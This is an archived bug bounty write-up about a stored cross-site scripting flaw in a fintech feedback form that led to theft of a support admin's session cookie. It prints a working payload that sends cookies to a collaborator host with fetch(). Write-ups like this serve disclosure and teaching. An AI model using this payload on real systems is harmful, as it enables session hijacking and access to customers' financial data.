# How a Simple Comment Box Almost Cost a Fintech Giant $15,000

- **Source URL:** https://medium.com/@21bec131/how-a-simple-comment-box-almost-cost-a-fintech-giant-15-000-3fe6e35daafd?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260430220432/https://medium.com/@21bec131/how-a-simple-comment-box-almost-cost-a-fintech-giant-15-000-3fe6e35daafd
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13438 (id 13438)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How a Simple Comment Box Almost Cost a Fintech Giant $15,000

The thrill of bug hunting isn’t in the lines of code; it’s in the silence of the “Aha!” moment.

Most people think bug bounty hunting is like a scene from *Mr. Robot* green text scrolling down a black screen while a hoodie-clad hacker frantically types against a countdown. In reality? It’s three hours of staring at a “Change Password” field, four cups of cold coffee, and one very lucky “what if?”

Last month, I stumbled onto a vulnerability that reminded me why the simplest bugs are often the deadliest. Here is the story of how a neglected feedback form turned into a **$4,500 bounty**.

## The Target: A “Bulletproof” Fintech App

I was looking at a major European fintech platform. Their security team is legendary; they pay top dollar and usually have a “fortress” mentality. I’d spent two days poking at their OAuth implementation and API endpoints with zero luck. Everything was sanitized. Everything was hardened.

I was about to close my laptop when I saw it: a tiny, unstyled **“Give us feedback”** button in the footer of their beta staging environment.

## The Vulnerability: The “Ghost” Admin

Most hunters ignore feedback forms because they usually just go to a third-party service like Zendesk. But this one felt… different. The URL stayed on the company’s internal domain.

I fired up Burp Suite and intercepted the POST request. The form sent three parameters:

1. `subject`
2. `message`
3. `user_id`

The `user_id` was my own UUID. Just for kicks, I changed my `user_id` to `1`.

**Response: 403 Forbidden.** Smart. They were checking if the sender matched the session.

But then I looked at the `message` parameter. It allowed HTML formatting for "rich text" feedback. I injected a simple XSS payload:

`<script>fetch('https://my-collab-server.com/log?c=' + document.cookie)</script>`

I hit send, went to bed, and forgot about it.

## The Payday: 48 Hours Later

Two days later, my phone buzzed. My collaborator server had a hit.

Not just any hit. It had captured a session cookie from an internal IP address. An employee in their support department had opened my feedback ticket in their internal dashboard. Because the dashboard didn’t sanitize the “message” field, my script executed in the employee’s browser.

**I wasn’t just a user anymore. I had the session of a Senior Admin.**

With that cookie, I could:

- View user bank details.
- Reset transaction PINs.
- Access internal API keys.

This was a classic **Stored Cross-Site Scripting (XSS)** leading to **Account Takeover (ATO)** of an internal staff member.

## The Reward

I wrote up the report immediately. No fluff — just the steps to reproduce, the impact, and the remediation (which was a simple fix of their Content Security Policy and input sanitization).

**MilestoneTimeframeReport Submitted —** 11:45 PM

**Triaged (Critical) —** 9:00 AM (Next Day)

**Bounty Awarded — $4,500**

The company was incredibly professional. They fixed the hole in under four hours and even gave me a small bonus for identifying the staging environment leak.

**Keywords:** *Bug Bounty, Cybersecurity, Ethical Hacking, XSS, Web Security, Infosec, Bug Hunting Stories, Fintech Security.*

𝒯𝒶𝓃𝓋𝒾 ♡
